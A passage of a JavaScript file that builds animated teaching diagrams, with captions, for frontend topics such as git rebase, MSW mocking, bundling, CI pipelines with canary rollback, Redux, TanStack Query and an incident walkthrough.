    {hide:['C','M','D2','F2'],tag:{B:'main',F:'feature'},cur:['D','F'],cap:'You create <b>feature</b> and commit D and E. Each commit points to its parent.'},
    {hide:['M','D2','F2'],tag:{C:'main',F:'feature'},cur:['C'],cap:'Meanwhile a teammate merges C. The branches have <b>diverged</b>.'},
    {hide:['D2','F2'],tag:{M:'main',F:'feature'},ok:['M'],edges:base.concat([['C','M'],['F','M']]),hot:[['C','M'],['F','M']],cap:'<b>Option 1: merge.</b> M has two parents. No existing commit changes, and the history shows what really happened.'},
    {hide:['M','D2','F2'],tag:{C:'main',F:'feature'},cap:'<b>Option 2: rebase.</b> Go back to the diverged state.'},
    {hide:['M','F2'],tag:{C:'main'},cur:['D2'],off:['D'],edges:base.concat([['C','D2']]),hot:[['C','D2']],cap:'Git copies D on top of C. The copy has a different parent, so it is a <b>new commit with a new id</b>: D&#39;.'},
    {hide:['M'],tag:{C:'main',F2:'feature'},ok:['D2','F2'],off:['D','F'],edges:base.concat([['C','D2'],['D2','F2']]),hot:[['C','D2'],['D2','F2']],cap:'E is copied too, and the feature label moves. The history is now a straight line. The old D and E are unused, which is a problem if <b>someone else</b> had built on them.'}]});
};

VIZ.mswflow=el=>{
  const b=hd(el,'Animated: one mocked request','Your component runs its real code. Only the network at the very end is replaced.');
  const N={t:['test',0.12,0.1],c:['<Todos />',0.5,0.1],f:['fetch()',0.85,0.1],m:['MSW',0.85,0.85],h:['handler',0.5,0.85],r:['real API',0.12,0.85]},E=[['t','c'],['c','f'],['f','m'],['m','h']];
  flowViz(b,{h:230,N,E,states:[
    {cur:['t','c'],off:['r'],hot:[['t','c']],cap:'The test renders the component, as a user would open the page.'},
    {cur:['c','f'],off:['r'],hot:[['c','f']],cap:'The component calls its <b>real</b> data-fetching code. Nothing in it is mocked.'},
    {cur:['f','m'],off:['r'],hot:[['f','m']],cap:'The request leaves the app, and <b>MSW intercepts it</b> at the network level.'},
    {cur:['m','h'],off:['r'],hot:[['m','h']],cap:'MSW finds a matching handler: <code>GET /api/todos</code>. The real API is never contacted.'},
    {ok:['h','m','f'],off:['r'],hot:[['m','h'],['f','m']],cap:'The handler returns JSON with a real status and headers, so parsing and error handling are tested too.'},
    {ok:['t','c'],off:['r'],hot:[['t','c']],cap:'The component shows the list, and <code>findByText</code> in the test resolves.'},
    {bad:['h','c'],off:['r'],hot:[['m','h']],cap:'For the error case, override the handler with a <b>500</b> for one test, and check the message and the retry button.'}]});
};

VIZ.bundler=el=>{
  const b=hd(el,'Animated: from files to chunks','Follow the imports from the entry file, then see what gets dropped and what gets split.');
  const N={m:['main.js',0.5,0],a:['App.js',0.5,0.33],u:['utils.js',0.16,0.66],c:['Chart.js',0.8,0.66],l:['chart-lib',0.8,1],o:['old.js',0.16,0]},E=[['m','a'],['a','u'],['a','c'],['c','l']],dash=[['a','c']];
  flowViz(b,{h:300,N,E,states:[
    {cur:['m'],edges:[],dash,cap:'Start at the <b>entry</b> file.'},
    {cur:['a'],ok:['m'],edges:E.slice(0,1),dash,cap:'Parse it and follow its imports. Each file becomes a module in the <b>graph</b>.'},
    {cur:['u','c'],ok:['m','a'],edges:E.slice(0,3),dash,cap:'App imports utils normally, and Chart with a dynamic <code>import()</code> (dashed line).'},
    {cur:['l'],ok:['m','a','u','c'],dash,cap:'Chart pulls in a large library. The graph is complete.'},
    {ok:['m','a','u','c','l'],off:['o'],dash,cap:'Nothing imports <b>old.js</b>, so it was never visited and is not in the bundle.'},
    {ok:['m','a','c','l'],cur:['u'],off:['o'],label:{u:'utils: format'},dash,cap:'<b>Tree shaking</b>: utils exports format and parse, but only format is used, so parse is removed.'},
    {ok:['m','a','u'],cur:['c','l'],off:['o'],label:{u:'utils: format'},dash,tag:{m:'chunk 1',c:'chunk 2'},cap:'<b>Code splitting</b>: the dynamic import is a split point. Chart and its library go into a second chunk that loads only when needed.'},
    {ok:['m','a','u','c','l'],off:['o'],label:{u:'utils: format'},dash,tag:{m:'app.3f9c1.js',c:'chart.a81d0.js'},cap:'Finally, minify and add <b>content hashes</b> so browsers can cache the files for a year.'}]});
};

VIZ.pipeline=el=>{
  const b=hd(el,'Animated: from pull request to production','Cheap checks run first and in parallel. The last steps show what happens when a release goes wrong.');
  const N={i:['npm ci',0.5,0],l:['lint',0.14,0.25],y:['types',0.4,0.25],t:['tests',0.68,0.25],b:['build',0.5,0.5],p:['preview',0.14,0.5],c:['canary 5%',0.5,0.75],o:['100%',0.5,1],r:['rollback',0.86,0.75]},E=[['i','l'],['i','y'],['i','t'],['l','b'],['y','b'],['t','b'],['b','p'],['b','c'],['c','o'],['c','r']];
  const all=['i','l','y','t'];
  flowViz(b,{h:330,N,E,states:[
    {cur:['i'],cap:'A pull request opens. <b>npm ci</b> installs exactly what the lockfile says.'},
    {ok:['i'],cur:['l','y','t'],hot:E.slice(0,3),cap:'Lint, types and tests run <b>in parallel</b>, so the wait is only as long as the slowest one.'},
    {ok:['i','l','t'],bad:['y'],off:['b','p','c','o','r'],cap:'A type error stops everything. The author finds out in two minutes, before anyone reviews it.'},
    {ok:all,cur:['b'],hot:E.slice(3,6),cap:'Fixed. The app is <b>built once</b>, and these exact files will go to production.'},
    {ok:all.concat('b'),cur:['p'],hot:[['b','p']],cap:'A <b>preview URL</b> lets people try the change, and the end-to-end smoke tests run against it.'},
    {ok:all.concat('b','p'),cur:['c'],hot:[['b','c']],cap:'After the merge, 5% of visitors get the new version while error rate and web vitals are compared.'},
    {ok:all.concat('b','p'),bad:['c'],cur:['r'],hot:[['c','r']],cap:'Errors went up, so traffic goes <b>back to the old version</b> straight away. Only 5% of people were affected.'},
    {ok:all.concat('b','p','c','o'),off:['r'],hot:[['c','o']],cap:'If the numbers stay healthy, the rollout continues to everyone.'}]});
};

VIZ.slidingwindow=el=>{
  const b=hd(el,'Animated: longest substring without repeats','The window grows on the right and shrinks on the left. Each character is visited once.');
  const S='abcabcbb',last={},states=[];let start=0,best=0,bs=0;
  states.push({a:0,z:-1,bs:0,best:0,cap:'Find the longest stretch of <code>abcabcbb</code> with no repeated character.'});
  for(let e=0;e<S.length;e++){const c=S[e],dup=last[c]!=null&&last[c]>=start;const from=start;if(dup)start=last[c]+1;last[c]=e;const len=e-start+1,nb=len>best;if(nb){best=len;bs=start;}
    states.push({a:start,z:e,bs,best,dup,cap:(dup?`<b>${c}</b> is already in the window, so the start jumps from ${from} to ${start}. `:`<b>${c}</b> is new, so the window grows. `)+`Window: <code>${S.slice(start,e+1)}</code>, length ${len}.${nb?' That’s a new best.':''}`});}
  states.push({a:-1,z:-2,bs,best,done:true,cap:`Done in one pass, O(n). The answer is <b>${best}</b>, for example <code>${S.slice(bs,bs+best)}</code>.`});
  stepPlayer(b,{h:130,states,dur:400,render:(svg,s,d,W)=>{
    const w=Math.min(56,(W-16)/S.length),x0=(W-w*S.length)/2;
    const g=svg.selectAll('g.c').data([...S]).join(en=>{const q=en.append('g').attr('class','c');q.append('rect').attr('y',30).attr('height',46).attr('rx',7);q.append('text').attr('class','ch').attr('y',59).attr('text-anchor','middle').attr('font-size',18).attr('font-weight',700).style('font-family','JetBrains Mono,monospace');q.append('text').attr('class','ix').attr('y',94).attr('text-anchor','middle').attr('font-size',11).attr('fill','var(--mute)');return q;});
    const inW=i=>i>=s.a&&i<=s.z,inB=i=>s.done&&i>=s.bs&&i<s.bs+s.best;
    g.attr('transform',(c,i)=>`translate(${x0+i*w},0)`);
    g.select('rect').attr('x',2).attr('width',w-4).transition().duration(d).attr('fill',(c,i)=>inB(i)?'color-mix(in srgb, var(--ok) 22%, var(--panel))':inW(i)?'color-mix(in srgb, var(--acc) 18%, var(--panel))':'var(--panel)').attr('stroke',(c,i)=>inB(i)?'var(--ok)':i===s.z?'var(--c3)':inW(i)?'var(--acc)':'var(--line2)').attr('stroke-width',(c,i)=>i===s.z?2.6:1.5);
    g.select('text.ch').attr('x',w/2).attr('fill','var(--ink)').text(c=>c);g.select('text.ix').attr('x',w/2).text((c,i)=>i);
    svg.selectAll('text.bst').data([0]).join('text').attr('class','bst').attr('x',x0+2).attr('y',18).attr('font-size',13).attr('font-weight',600).attr('fill','var(--acc)').text('best so far: '+s.best);
  }});
};

VIZ.classlife=el=>{
  const b=hd(el,'Animated: the life of a class component','Mount, update and unmount, with the methods React calls at each step.');
  const N={c:['constructor',0.2,0],r:['render',0.5,0.25],m:['componentDidMount',0.22,0.5],s:['shouldComponentUpdate',0.8,0],u:['componentDidUpdate',0.78,0.74],x:['componentWillUnmount',0.5,1]},E=[['c','r'],['r','m'],['s','r'],['r','u'],['m','x'],['u','x']];
  flowViz(b,{h:290,N,E,states:[
    {cur:['c'],tag:{c:'mount'},cap:'<b>Mount.</b> The constructor sets the first state. No side effects here.'},
    {ok:['c'],cur:['r'],hot:[['c','r']],cap:'<code>render</code> describes the UI. It must be pure, because React may call it more than once.'},
    {ok:['c','r'],cur:['m'],hot:[['r','m']],cap:'The DOM is ready. <code>componentDidMount</code> runs before the browser paints: connect, subscribe, fetch.'},
    {off:['c','m'],cur:['s'],tag:{s:'update'},cap:'<b>Update.</b> Props or state changed. <code>shouldComponentUpdate</code> may return false to skip the render.'},
    {off:['c','m'],ok:['s'],cur:['r'],hot:[['s','r']],cap:'<code>render</code> runs again with the new props and state.'},
    {off:['c','m'],ok:['s','r'],cur:['u'],hot:[['r','u']],cap:'<code>componentDidUpdate(prevProps)</code>: compare with the previous props before doing anything, or you can loop forever.'},
    {off:['c','s','r','u','m'],bad:['x'],tag:{x:'unmount'},cap:'<b>Unmount.</b> Undo everything: disconnect, unsubscribe, clear timers.'},
    {ok:['m','u','x'],off:['c','r','s'],cap:'With hooks, these three become <b>one</b> <code>useEffect</code> with a cleanup and dependencies.'}]});
};

VIZ.reduxflow=el=>{
  const b=hd(el,'Animated: one dispatch through Redux','Data moves in one direction. This follows an async thunk that loads a cart.');
  const N={u:['UI',0.14,0.5],d:['dispatch',0.34,0],w:['middleware',0.74,0],a:['API',0.9,0.5],r:['reducer',0.66,1],s:['store',0.28,1]},E=[['u','d'],['d','w'],['w','a'],['w','r'],['r','s'],['s','u']];
  flowViz(b,{h:260,N,E,states:[
    {cur:['u'],cap:'The user opens the cart.'},
    {ok:['u'],cur:['d'],hot:[['u','d']],cap:'<code>dispatch(fetchCart(7))</code>. This isn’t a plain action but a <b>thunk</b>: a function.'},
    {ok:['u','d'],cur:['w'],hot:[['d','w']],cap:'The thunk middleware sees a function and calls it with <code>dispatch</code> and <code>getState</code>. The reducer isn’t involved yet.'},
    {cur:['w','r'],hot:[['w','r']],tag:{r:'pending'},cap:'It first dispatches <code>cart/fetch/pending</code>, so the reducer sets the status to loading.'},
    {ok:['w'],cur:['a'],hot:[['w','a']],cap:'The request runs here, outside the reducer, which has to stay pure.'},
    {ok:['a','w'],cur:['r'],hot:[['w','r']],tag:{r:'fulfilled'},cap:'The response arrives as <code>cart/fetch/fulfilled</code>. The reducer works out the next state from the current one.'},
    {ok:['r'],cur:['s'],hot:[['r','s']],cap:'The store saves the new state and tells its subscribers.'},
    {ok:['s'],cur:['u'],hot:[['s','u']],cap:'Each <code>useSelector</code> runs again. Only components whose selected value changed render.'}]});
};

VIZ.queryflow=el=>{
  const b=hd(el,'Animated: what TanStack Query does with one key','Fresh data is reused, stale data is shown and refreshed, unused data is deleted.');
  const N={a:['Product page',0.2,0],c:['Cart badge',0.78,0],q:["cache ['product', 1]",0.5,0.5],s:['API',0.5,1]},E=[['a','q'],['c','q'],['q','s']];
  flowViz(b,{h:250,N,E,states:[
    {cur:['a'],off:['c'],tag:{q:'empty'},hot:[['a','q']],cap:'A component asks for product 1. The cache has nothing: <code>isPending</code>, so show a skeleton.'},
    {cur:['s'],ok:['a'],off:['c'],tag:{q:'fetching'},hot:[['q','s']],cap:'One request goes to the API.'},
    {cur:['c'],ok:['a'],tag:{q:'fetching'},hot:[['c','q']],cap:'Another component wants the same key. It joins the request already running, so there’s no second one.'},
    {ok:['a','c','q'],tag:{q:'fresh'},cap:'The data arrives and both show it. Until <code>staleTime</code> is over, it counts as <b>fresh</b> and nothing is refetched.'},
    {ok:['a','c'],cur:['q'],tag:{q:'stale'},cap:'After <code>staleTime</code> it’s <b>stale</b>. It’s still shown, and nothing happens until something triggers a refetch.'},
    {ok:['a','c','q'],cur:['s'],tag:{q:'stale + fetching'},hot:[['q','s']],cap:'The user returns to the tab. The old data stays visible while new data loads: <code>isFetching</code>, not <code>isPending</code>.'},
    {ok:['a','c'],bad:['q'],cur:['s'],tag:{q:'invalidated'},hot:[['q','s']],cap:'After a mutation, <code>invalidateQueries</code> marks it stale and refetches immediately.'},
    {off:['a','c','q'],tag:{q:'gcTime'},cap:'Both components unmount. After <code>gcTime</code> (5 minutes), the entry is removed from memory.'}]});
};

VIZ.cachecomp=el=>{
  const b=hd(el,'Animated: one page with Cache Components','A product page with a static part, a cached part and a personal part.');
  const N={p:['Page',0.5,0],n:['Nav',0.14,0.5],i:['Product',0.5,0.5],t:['CartSummary',0.83,0.5],c:["'use cache'",0.42,1],k:['cookies()',0.83,1]},E=[['p','n'],['p','i'],['p','t'],['i','c'],['t','k']];
  flowViz(b,{h:260,N,E,states:[
    {cur:['p'],cap:'One route with three kinds of content. In the old model, one <code>cookies()</code> call made all of it dynamic.'},
    {ok:['n'],cur:['p'],tag:{n:'static'},cap:'<b>At build:</b> Nav uses no data, so it goes into the static shell.'},
    {ok:['n','i','c'],tag:{n:'static',i:'cached'},hot:[['i','c']],cap:'Product calls a function marked <code>use cache</code>. Its result can be reused, so it can be in the shell too.'},
    {ok:['n','i','c'],cur:['t','k'],tag:{n:'static',i:'cached',t:'skeleton'},hot:[['t','k']],cap:'CartSummary reads cookies. It can’t be prepared, so the shell contains its <b>Suspense fallback</b>.'},
    {ok:['p','n','i'],off:['c','k'],tag:{p:'visitor arrives',t:'skeleton'},cap:'<b>On request:</b> the shell is sent immediately. The visitor already sees the product.'},
    {ok:['p','n','i'],cur:['t','k'],off:['c'],tag:{t:'streaming'},hot:[['t','k']],cap:'In the same response, the server reads the cookie, renders the cart and streams it into the gap.'},
    {ok:['p','n','t'],bad:['c'],cur:['i'],tag:{i:'updateTag'},hot:[['i','c']],cap:'Someone edits the product. <code>updateTag</code> expires only that entry. Nav and the other products stay cached.'}]});
};

VIZ.scenarioflow=el=>{
  const b=hd(el,'Animated: one incident in five steps','“Since this morning, the Pay button does nothing.” Follow it from the report to the prevention.');
  const N={r:['Report',0.12,0.1],s:['Scope',0.38,0.1],p:['Protect',0.66,0.1],i:['Isolate',0.88,0.55],f:['Fix',0.6,0.95],v:['Prevent',0.28,0.95]},E=[['r','s'],['s','p'],['p','i'],['i','f'],['f','v']];
  flowViz(b,{h:250,N,E,states:[
    {cur:['r'],cap:'A customer writes: “The Pay button does nothing.” You don’t know yet whether it’s one person or everyone.'},
    {ok:['r'],cur:['s'],hot:[['r','s']],cap:'<b>Scope.</b> Error tracking shows 8% of sessions, only Safari, starting at 10:05. The release was at 10:00.'},
    {ok:['r','s'],cur:['p'],hot:[['s','p']],cap:'<b>Protect.</b> It began with the release and it costs money, so roll back first. Payments work again at 10:20.'},
    {ok:['r','s','p'],cur:['i'],hot:[['p','i']],cap:'<b>Isolate.</b> Now there’s time. In Safari, the payment window opens after an <code>await</code>, and the browser blocks it as a popup.'},
    {ok:['r','s','p','i'],cur:['f'],hot:[['i','f']],cap:'<b>Fix.</b> Open the window directly in the click, then load the address into it. Test it in Safari.'},
    {ok:['r','s','p','i','f'],cur:['v'],hot:[['f','v']],cap:'<b>Prevent.</b> Run the checkout test in WebKit too, and set an alert on completed payments per minute.'},
    {ok:['r','s','p','i','f','v'],cap:'In the interview, walk through the same five steps. The exact cause matters less than the order.'}]});
};

window.addEventListener('hashchange',route);route();
}
